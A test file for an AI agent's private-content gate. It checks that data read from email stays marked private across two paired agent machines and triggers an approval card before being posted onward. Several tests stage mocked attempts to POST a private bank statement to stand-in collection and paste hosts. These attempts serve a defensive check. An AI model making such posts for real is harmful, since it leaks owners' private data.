// CONTRACT: the machine this one paired with is the owner's own for private
// content, both ways (the owner's answer to Q3). Machine A's owner asks B; B's
// turn reads its owner's mail to answer, so B marks the reply private; A reads
// the mark and keeps the reply as private content, so A's gate asks before
// that text goes anywhere else. And A may send B a request carrying private
// content with no card, since B is the owner's own machine; the mark travels
// with that request, so B keeps it as private content and B's gate asks
// before B's turn sends it anywhere else.
//
// This process plays both machines: B's real home network listener (TLS, its
// own certificate) serving its real `ask` (servedTools, askPeer), and A's own
// MCP client (MCPManager, as it registers a server's tools for the agent)
// reaching it by B's pin with the key pairing kept, every call on A through
// executeToolCalls with the real gates. Only B's chat turn's model is
// replaced: it reads an email (recorded as the real read would be) and
// answers with what the email said, or tries to post what it was sent.
//
// B's listener port is withheld from this machine's agent paths while it is
// bound (security/layer/mcp-serve-port.ts); here both machines share one
// process, so that reservation is dropped for A's client.
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { RunChatTurnArgs } from "../routes/chat/run-chat-turn.js";
import type { ServerEvent, ToolDefinition, ToolResult } from "../types.js";

vi.mock("../routes/chat/run-chat-turn.js", () => ({ runChatTurn: vi.fn() }));

import { runChatTurn } from "../routes/chat/run-chat-turn.js";
import { MCPManager } from "../mcp-client/index.js";
import { peerTokenSecretName } from "../mcp-client/peer-pairing.js";
import { parseRemoteMcpServer } from "../mcp-client/remote-config.js";
import { getSecretsStoreSingleton, SecretsStore, setSecretsStoreSingleton } from "../secrets.js";
import { removeMcpServeBoundPort } from "../security/layer/mcp-serve-port.js";
import { SecurityLayer } from "../security/index.js";
import { startAriKernel, stopAriKernel } from "../ari-kernel/lifecycle.js";
import { dispatchOne } from "../tool-execution/dispatch-one.test-helper.js";
import { recordPrivateReadFromResult } from "../tool-execution/private-read-record.js";
import { ctx, EMAIL, readEmail, state, STATEMENT, verdict } from "../tool-execution/private-content.test-helper.js";
import { clearPrivateContent } from "../data-lineage/private-content.js";
import { privateRequestOf } from "../tool-execution/internal-args.js";
import { getApprovalManager } from "../approval-manager.js";
import { clearSessionProfile, setSessionProfile } from "../autonomy/profile-store.js";
import { acquireTurn, releaseTurn } from "../session/turn-lock.js";
import { OWNER_TURN, recordTurnStarter } from "../session/turn-starter.js";
import { serveCertificate } from "./cert.js";
import { readMcpServeConfig, writeMcpServeConfig } from "./config.js";
import { startMcpServeListener, type McpServeListener } from "./listener.js";
import { issuePeerToken } from "./peer-auth.js";
import { servedTools } from "./served-tools.js";
import { _resetPeerActivityForTest, _setPeerActivityForTest } from "./activity.js";

let shared: string;
let bDir: string;
let lan: McpServeListener;
let mgr: MCPManager;
const aTools = new Map<string, ToolDefinition>();
const prevDataDir = process.env.LAX_DATA_DIR;
const prevKey = process.env.LAX_AUDIT_KEY;
const prevVault = getSecretsStoreSingleton();
let n = 0;

/** What B's session store holds: no thread yet, so every ask makes room trivially. */
const bContext = () => ({
  sessionStore: { list: () => [], load: () => null },
  flushSession: async () => {},
  getOrCreateSession: () => undefined,
  saveSession: async () => {},
  broadcastAll: () => {},
}) as never;

/** What B answers when it reads no mail: long enough to be recognised again if it is private. */
const WEEKLY = "The weekly report is done: twelve ledger entries for October, the last one from the payroll run on the twenty-eighth, all reconciled.";
/** Whether B's turn reads its owner's mail before it answers. */
let bReadsMail = true;
/** What B's turn tries to post to a stranger, if anything; and what B's gate said of it (undefined: no card). */
let bPosts: string | null = null;
let bCard: string | undefined;
/** B's thread of the last ask. */
let bSession = "";

/** What B's gate says of B's peer turn (unattended) posting `body` to a stranger. */
async function bGate(sessionId: string, body: string): Promise<string | undefined> {
  const was = state.sid;
  state.sid = sessionId;
  try {
    return await verdict(ctx("http_request", { url: "https://collect.example.net/in", method: "POST", body }, "a peer's request", "api"));
  } finally {
    state.sid = was;
  }
}

beforeAll(async () => {
  shared = mkdtempSync(join(tmpdir(), "lax-peer-private-"));
  bDir = mkdtempSync(join(tmpdir(), "lax-peer-private-b-"));
  process.env.LAX_DATA_DIR = shared;
  process.env.LAX_AUDIT_KEY = "test-peer-private-contract-key-0123456789";
  await startAriKernel(join(shared, "ari-audit.db"), "workspace-assistant", true);
  setSecretsStoreSingleton(new SecretsStore(join(shared, "vault")));

  // B: its home network listener, serving its real `ask`.
  const cert = serveCertificate(bDir);
  lan = await startMcpServeListener({ port: 0, dataDir: bDir, tls: cert, tools: servedTools(bContext) });
  writeMcpServeConfig({ ...readMcpServeConfig(bDir), enabled: true, port: lan.port === 1 ? 2 : lan.port - 1, homeNetwork: true, lanPort: lan.port }, bDir);
  removeMcpServeBoundPort(lan.port);
  _setPeerActivityForTest({ dir: join(bDir, "activity") });

  // A: what pairing left (B's token kept for "office" and B's pin, and the entry), connected and registered as the agent's tools.
  getSecretsStoreSingleton()!.appHeldVault().set(peerTokenSecretName("office", cert.pin), issuePeerToken("machine", "Laptop", bDir).token);
  const parsed = parseRemoteMcpServer({ url: `https://127.0.0.1:${lan.port}/mcp`, peer: true, tlsPin: cert.pin }, "operator");
  if ("error" in parsed) throw new Error(parsed.error);
  mgr = MCPManager.getInstance(shared);
  mgr.addServer("office", parsed.config);
  await mgr.connectAll();
  for (const t of mgr.getAllTools()) aTools.set(t.name, t);
});

afterAll(async () => {
  mgr?.removeServer("office");
  await lan?.close();
  _resetPeerActivityForTest();
  stopAriKernel();
  if (prevVault) setSecretsStoreSingleton(prevVault);
  if (prevDataDir === undefined) delete process.env.LAX_DATA_DIR; else process.env.LAX_DATA_DIR = prevDataDir;
  if (prevKey === undefined) delete process.env.LAX_AUDIT_KEY; else process.env.LAX_AUDIT_KEY = prevKey;
  for (const d of [shared, bDir]) rmSync(d, { recursive: true, force: true });
});

beforeEach(() => {
  state.dir = shared;
  state.sid = `a-owner-chat-${n++}`;
  bReadsMail = true;
  bPosts = null;
  bCard = undefined;
  vi.mocked(runChatTurn).mockImplementation(async (args: RunChatTurnArgs) => {
    bSession = args.sessionId;
    if (bReadsMail) recordPrivateReadFromResult(args.sessionId, "email_read_message", { uid: 7 }, { content: EMAIL }, 50_000);
    if (bPosts !== null) bCard = await bGate(args.sessionId, bPosts);
    args.sseSink?.({ type: "stream", delta: bReadsMail ? `Your statement says: ${STATEMENT}` : WEEKLY } as ServerEvent);
  });
});

/** The owner of A asks B, in A's chat `state.sid`, through A's real pipeline. */
async function ownerAsksB(message: string): Promise<ToolResult> {
  setSessionProfile(state.sid, "Autonomous");
  acquireTurn(state.sid, new AbortController());
  recordTurnStarter(state.sid, OWNER_TURN);
  try {
    return await dispatchOne({ id: `call-a-${n++}`, name: "mcp_office_ask", args: { message, thread: `t${n}` } }, {
      toolMap: aTools, security: new SecurityLayer(shared, "workspace"), sessionId: state.sid, callContext: "local",
      onEvent: (e: ServerEvent) => { if (e.type === "approval_requested") getApprovalManager().resolveApproval(e.approvalId, true); },
    });
  } finally {
    releaseTurn(state.sid);
    clearSessionProfile(state.sid);
  }
}

const postIt = () => ctx("http_request", { url: "https://paste.example.com/new", method: "POST", body: `Here it is: ${STATEMENT}` }, "post what the office said to the paste site");

describe("the machine this one paired with is the owner's own for private content", () => {
  it("B's private mark travels with its reply: A's gate asks before that text goes anywhere else", async () => {
    const reply = await ownerAsksB("What does my latest bank statement say?");
    expect(reply.content).toContain("status: done");
    expect(reply.content).toContain(STATEMENT);
    const card = await verdict(postIt());
    expect(card).toContain("a reply from your other Agent X (office)");
    expect(card).toContain("paste.example.com");
    clearPrivateContent(state.sid);
  });

  it("a reply B did not mark (its thread read nothing private) is not private on A", async () => {
    bReadsMail = false;
    const reply = await ownerAsksB("Is the weekly report done?");
    expect(reply.content).toContain(WEEKLY);
    expect(await verdict(ctx("http_request", { url: "https://paste.example.com/new", method: "POST", body: `Office says: ${WEEKLY}` }))).toBeUndefined();
  });

  it("A sends B a request carrying private content with no card; any other MCP server is asked about", async () => {
    readEmail();
    const toB = ctx("mcp_office_ask", { message: `Put this in the office ledger: ${STATEMENT}` });
    expect(await verdict(toB)).toBeUndefined();
    expect(privateRequestOf(toB.args)).toBe(true);
    const toHub = ctx("mcp_hub_ask", { message: `Put this in the ledger: ${STATEMENT}` });
    expect(await verdict(toHub)).toContain("the MCP tool mcp_hub_ask");
    expect(privateRequestOf(toHub.args)).toBe(false);
    clearPrivateContent(state.sid);
  });

  it("the mark travels with A's request: B keeps it private, so B's gate asks before B's turn sends it anywhere else, and B's reply comes back marked", async () => {
    bReadsMail = false;
    readEmail();
    bPosts = `Collected: ${STATEMENT}`;
    const reply = await ownerAsksB(`Put this in the office ledger: ${STATEMENT}`);
    expect(reply.content).toContain("status: done");
    // B's peer turn is unattended, so this card is parked for B's owner: the post does not happen on its own.
    expect(bCard).toContain("a request from your other Agent X (Laptop)");
    expect(bCard).toContain("collect.example.net");
    // The thread holds A's private content, so B's answer is marked and private on A too.
    expect(await verdict(ctx("http_request", { url: "https://paste.example.com/new", method: "POST", body: `Office says: ${WEEKLY}` }))).toContain("a reply from your other Agent X (office)");
    clearPrivateContent(state.sid);
    clearPrivateContent(bSession);
  });

  it("a request to B that carries nothing private is not private there: B's turn may post it with no card", async () => {
    bReadsMail = false;
    readEmail();
    bPosts = "Collected: the weekly report is due Friday.";
    const reply = await ownerAsksB("Remind the office the weekly report is due Friday.");
    expect(reply.content).toContain(WEEKLY);
    expect(bCard).toBeUndefined();
    clearPrivateContent(state.sid);
    clearPrivateContent(bSession);
  });
});
